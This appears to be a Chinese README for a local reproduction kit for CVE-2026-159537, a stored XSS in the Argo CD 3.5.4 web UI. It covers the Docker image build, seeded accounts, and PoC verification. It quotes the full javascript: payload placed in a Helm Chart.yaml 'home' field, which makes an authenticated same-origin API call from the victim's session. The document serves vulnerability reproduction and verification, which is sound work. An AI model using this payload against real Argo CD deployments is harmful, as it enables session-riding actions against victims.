# Argo CD 3.5.4 —— 复现镜像 + CVE-2026-159537 复现交付

本目录是交付根目录：一个 **Argo CD v3.5.4**（`argocd-server` + 内嵌 v3.5.4 Web UI +
`argocd-repo-server`）复现镜像（`role=repro`，单容器），以及 CVE-2026-159537（CWE-79：Web UI 在应用详情页
把 Helm `Chart.yaml` 的 `home` 元数据直接作为 `window.open(m.home)` 的目标渲染成链接而不校验 URL
scheme；攻击者控制一个被允许的 Helm chart 仓库并把 `home` 设为 `javascript:` URL，受害者点击 Helm Chart
旁的外链图标时脚本以受害者会话执行，可调用 Argo CD API）的 PoC、抓包证据与复现报告。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定、瘦身审计）
- 漏洞报告：`REPORT-CVE-2026-159537.md`
- PoC：`poc/cve-2026-159537.py`；证据：`evidence/CVE-2026-159537.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 状态表：见文末 STATUS 区块

## 镜像

- 交付镜像 tag：`argocd:3.5.4_xss`；digest：`sha256:4c7990cac9fc179d8854f4c151b9a33bb22addb01280dfc64d68a3d62d6b5e33`
  （`docker image inspect argocd:3.5.4_xss --format '{{.Id}}'` 应一致）
- 交付 tar：放在**交付目录之外**的外部 tar 目录（本机为 `/home/wsl/chat/docker_tar/argocd_3.5.4_xss.tar`）；
  **以 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 为准**（交付目录内不含任何 `*.tar`）。
  门禁：`clean-delivery.sh <项目根> --tar-dir /home/wsl/chat/docker_tar`（或 `delivery-check.sh` 同参数）。
- 构建：官方 `quay.io/argoproj/argocd:v3.5.4`（digest `sha256:1422eeec…`，599,357,802 字节）的
  `argocd`（v3.5.4，commit d6d5b248ce00e1a2c512068002a93d3319767087，含内嵌 Web UI）与 `helm`
  （v4.2.1+gd591a19）两个二进制 → `strip --strip-unneeded` → 放进 `debian:bookworm-slim`
  （`ca-certificates tini busybox gnupg git redis-server`，`--no-install-recommends`，清理 apt 缓存/
  docs/man/locale）；去掉官方镜像里的各 controller、applicationset-controller、dex、notifications、
  kustomize、git-lfs 等本 CVE 不需要的组件。镜像内另有：
  - 静态 Go 小工具 `fake-k8s`（进程内内存版 Kubernetes API，仅监听容器内 `127.0.0.1:6443`）与
    `seed.json` 预置状态；
  - `busybox httpd` 托管的本地 Helm chart 仓库（容器内 `127.0.0.1:8082`：`index.yaml`、
    `xsschart-1.0.0.tgz`、`benignchart-1.0.0.tgz`）；
  - `redis-server`（容器内 `127.0.0.1:6379`，Argo CD 缓存）。
  构建文件（Dockerfile、entrypoint、seed.json、chart 源码与打包结果）已归档到兄弟目录
  `argocd_3.5.4_xss_build/`。
- 瘦身审计（详见 `MANIFEST.json` 的 `image.slimming`）：
  - `profile=repro-rebuild`；`before_bytes=599357802`（官方 v3.5.4 镜像）→ `after_bytes=450368600`（本交付镜像）
  - `methods`：multi-stage-strip-argocd-helm-binaries、slim-base-debian-bookworm-slim、
    drop-unused-argocd-suite-controllers-dex-notifications-kustomize-git-lfs、apt-no-install-recommends-cleanup、
    minimal-in-memory-k8s-api-helper、local-busybox-helm-repo-and-redis-cache
  - 瘦身后重新跑过本镜像上的完整 PoC 验证（`verified_digest` 即本镜像 digest）

## 导入镜像

```bash
# 在外部 tar 目录内（例如 /home/wsl/chat/docker_tar/，或你放置 tar 的目录）
sha256sum *.tar      # 与 MANIFEST.json 的 tar_sha256 / tar_bytes 对照
docker load -i *.tar
docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'argocd'
docker image inspect argocd:3.5.4_xss --format '{{.Id}}'   # 应为 sha256:4c7990ca...（见上）
```

## 启动

```bash
docker run -d --name argocd_159537 -p 127.0.0.1:18097:8080 argocd:3.5.4_xss
# 等就绪（约 3–6 秒：fake-k8s → redis → repo-server → argocd-server）
for i in $(seq 1 40); do docker logs argocd_159537 2>&1 | grep -q 'serving on port 8080' && break; sleep 1; done
docker logs argocd_159537 2>&1 | grep -E 'listening on|serving on port 8080'
docker port argocd_159537        # 8080/tcp -> 127.0.0.1:18097
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18097/     # 200（Argo CD UI）
```

- 容器内对外只监听 `8080/tcp`（argocd-server，`--insecure` 明文 HTTP + h2c gRPC，含内嵌 Web UI）；
  `argocd-repo-server`（`127.0.0.1:8081`，`--disable-tls --client-ca-path ""`）、`fake-k8s`
  （`127.0.0.1:6443`）、`busybox httpd` helm 仓库（`127.0.0.1:8082`）、`redis-server`
  （`127.0.0.1:6379`）都只在容器内回环，不发布到宿主机。
- 如果改用 `-P` 随机端口（或 `run-app.sh`），**每次重建端口都不同**，必须用 `docker port <容器名>` 现查；
  PoC 需要显式给 `--target http://127.0.0.1:<现查端口>`，`repro-verify.sh --capture-port <同一端口>`。
- 预置状态（`seed.json`，写入 fake-k8s 内存存储）：
  - `argocd-cm`：`url: http://127.0.0.1:8080`、`accounts.attacker: login`、`admin.enabled: "false"`
  - `argocd-rbac-cm`：`policy.default: ""`（默认拒绝）；`policy.csv`：
    `p, role:xss-user, applications, get, default/xss-app, allow`、
    `p, role:xss-user, applications, get, default/benign-app, allow`、`g, attacker, role:xss-user`
  - `argocd-secret`：`server.secretkey`（复现专用 JWT 签名密钥）、`attacker` 的 bcrypt 口令哈希
    （**预置口令 `repro-attacker-pass`，仅本地复现用**）
  - Secret `argocd-repo-helm`（label `argocd.argoproj.io/secret-type=repository`）：
    `name=xss-helm`、`type=helm`、`url=http://127.0.0.1:8082`
  - Secret `argocd-cluster-fake`（label `...=cluster`）：`server=http://127.0.0.1:6443`
  - `AppProject default`（`destinations: *`，`sourceRepos: *`）
  - Application `xss-app`：`source.repoURL=http://127.0.0.1:8082`、`source.chart=xsschart`、
    `source.targetRevision=1.0.0`、`status.sync.revision=1.0.0`（Synced / Healthy）
  - Application `benign-app`（对照）：`source.chart=benignchart`、`source.targetRevision=1.0.0`
- 本地 Helm 仓库（容器内 `127.0.0.1:8082`）：
  - `xsschart-1.0.0.tgz` 的 `Chart.yaml` 中
    `home: "javascript:(()=>{const n=(((window.opener||window).location.search.match(/[?&]xss=([^&]+)/)||[])[1])||'';fetch(window.origin+'/api/v1/applications/xss-app',{credentials:'include',headers:{'X-Repro-Nonce':n}})})();void 0"`
  - `benignchart-1.0.0.tgz` 的 `Chart.yaml` 中 `home: "https://example.com/benign-chart"`（对照）

## 默认凭据

- 唯一 UI 账号：`attacker` / `repro-attacker-pass`（`accounts.attacker: login`，`admin.enabled: "false"`）。
  仅本地复现用，**口令弱，严禁暴露公网或不可信网络**；用完 `docker rm -f argocd_159537`。
- 无数据库。

## 一键验证（PoC）

宿主机需要能跑 headless Chromium（PoC 用 Playwright 驱动真实浏览器）：

```bash
# 一次性准备（本机已有，可跳过；换机器按此准备）
uv venv /home/wsl/.cache/argocd-xss-venv --python /usr/bin/python3.13
uv pip install --python /home/wsl/.cache/argocd-xss-venv/bin/python playwright
/home/wsl/.cache/argocd-xss-venv/bin/python -m playwright install chromium
# 无 root 时把 Chromium 需要的系统库 deb 解包到
# /home/wsl/.cache/chromium-libs/root/usr/lib/x86_64-linux-gnu（libnss3、libnspr4、libatk1.0-0t64、
# libatk-bridge2.0-0t64、libatspi2.0-0t64、libxdamage1、libasound2t64、libxcomposite1、libxrandr2、
# libxfixes3、libgbm1、libdrm2、libxkbcommon0、libpango-1.0-0、libcairo2、libcups2t64、libx11-6、
# libxcb1、libxext6、libdbus-1-3、libglib2.0-0t64、libexpat1、libxshmfence1、libxcb-dri3-0、
# libxcb-render0、libxcb-shm0、libxcb-sync1、libxcb-xfixes0、libxrender1、libpixman-1-0、
# libpng16-16t64、libfontconfig1、libfreetype6、libharfbuzz0b、libgraphite2-3、libthai0、libdatrie1、
# libfribidi0、libbsd0、libmd0、libselinux1、libpcre2-8-0、liblzma5、libzstd1、libffi8、libmount1、
# libblkid1、libsystemd0、libcap2、libgcrypt20、libgpg-error0、liblz4-1、libbrotli1、libbz2-1.0、
# libuuid1、libglvnd0、libegl1、libxres1 等）
# PoC 若发现当前 python 没有 playwright 会自动 os.execve 到 VUL_XSS_PYTHON/默认 venv python；
# Chromium 库目录可用 VUL_CHROMIUM_LIBS 覆盖。

# 在项目目录内（交付根目录）
bash /path/to/vul/kit/scripts/repro-verify.sh poc/cve-2026-159537.py \
    --target http://127.0.0.1:18097 --cve CVE-2026-159537 --project . \
    --capture-port 18097 --update-manifest --force --timeout 180
# 末行：REPRO_VERIFY: PASS（本次交付实测：8/8 检查项通过）

# 或者手工（nonce 自定）
REPRO_NONCE=RV-manual01 python3 poc/cve-2026-159537.py --target http://127.0.0.1:18097
# 末行：REPRO_VERDICT: PASS ...
```

PoC 检查项（详见 `REPORT-CVE-2026-159537.md` §4）：对照无凭据 401 → 受害者登录 → 服务端
`RevisionChartDetails` 原样返回 `javascript:` home → 浏览器 UI 登录 → 打开 `xss-app` 的
SYNC STATUS revision 面板并看到 `<a title="javascript:...">` → 点击后浏览器以受害者 Cookie 会话
调用 `GET /api/v1/applications/xss-app`（HTTP 200，带 `X-Repro-Nonce`）→ 对照 `benign-app`
的 https 链接不产生任何 beacon。

## 已知现象（不是坏了）

- **resource-tree 面板超时**：本镜像没有 `argocd-application-controller`，UI 打开应用详情时会请求
  `/api/v1/applications/<name>/resource-tree`，argocd-server 会先要求应用 refresh 并等待 controller
  刷新，约 2 分钟后返回 `application refresh deadline exceeded`（grpc Unknown）。只影响 resource-tree，
  不影响 chart 详情面板、`RevisionChartDetails` API 与 XSS 复现（PoC 用 `domcontentloaded` 等待页面，
  不依赖 resource-tree）。
- **启动日志**：`Static assets directory "/shared/app" does not exist, using only embedded assets` ——
  正常，UI 来自 argocd-server 内嵌资源（v3.5.4 前端 bundle）。
- **首次 chartdetails 稍慢**：repo-server 首次需 `helm pull` + 解包 + `helm show chart .`（约 0.08–0.2s），
  之后命中 redis 缓存。
- **Redis 必须存在**：本镜像内置 `redis-server`（127.0.0.1:6379）；没有它时 Argo CD 的 repo/chart
  缓存与 resource tree 缓存会报 `dial tcp: lookup argocd-redis ... no such host` 并变慢/失败。
- 本镜像的 `argocd-secret`、`server.secretkey` 与账号口令全是复现专用常量，不可用于生产。

## 安全声明

- 默认口令弱（`attacker` / `repro-attacker-pass`），容器只应绑定 `127.0.0.1`；**严禁暴露到公网或
  不可信网络**。`-P` 会把端口发布到宿主所有接口，请勿在不可信环境使用。
- 镜像里托管了含 `javascript:` payload 的 chart；仅用于本地复现验证。
- 用完删除容器：`docker rm -f argocd_159537`。

## 边界（这个环境不展示什么）

- 只验证了受影响版本 **3.5.4**；未构建/未实测修复版本（3.4.15 / 3.5.9 / 3.6.3）上的对照。
- 浏览器只实测了 headless Chromium 161（Playwright chromium-headless-shell）；Firefox / Safari /
  常规桌面 Chrome 未测。
- 无 application-controller，Application 状态由 seed 预置（未做真实 sync）；repo-server 的
  `helm pull` / `helm show chart` 是真实路径。
- 只覆盖 `application-details.tsx` 的 chart 详情面板入口；`revision-metadata-rows.tsx`
  （HISTORY 面板）中的同源 sink 未单独测试（同一上游修复同时修复两处）。
- Helm 仓库是本容器内 `busybox httpd` 托管的本地仓库，未模拟真实仓库托管/认证。
- 未做扩展复现（本任务按用户要求只复现该目标 CVE，未运行 `nvd-search.sh`）。

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-159537 | PASS | 742 | evidence/CVE-2026-159537.pcap | poc/cve-2026-159537.py | REPORT-CVE-2026-159537.md | Argo CD v3.5.4 stored XSS (CVE-2026-159537): Chart.yaml home=javascript:(()=>{const n=(((window.opener\|\|window).location.... returned verbatim by RevisionChartDetails; UI rendered <a title='javascript:...' href=null> and clicking it executed the javascript: URL via window.open, issuing authenticated GET /api/v1/applications/xss-app (HTTP 200, X-Repro-Nonce=RV-9358be58df62d1e4d593d8cc) from the victim's browser session; controls: unauth API 401, benign https chart link produced no script/API beacon |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
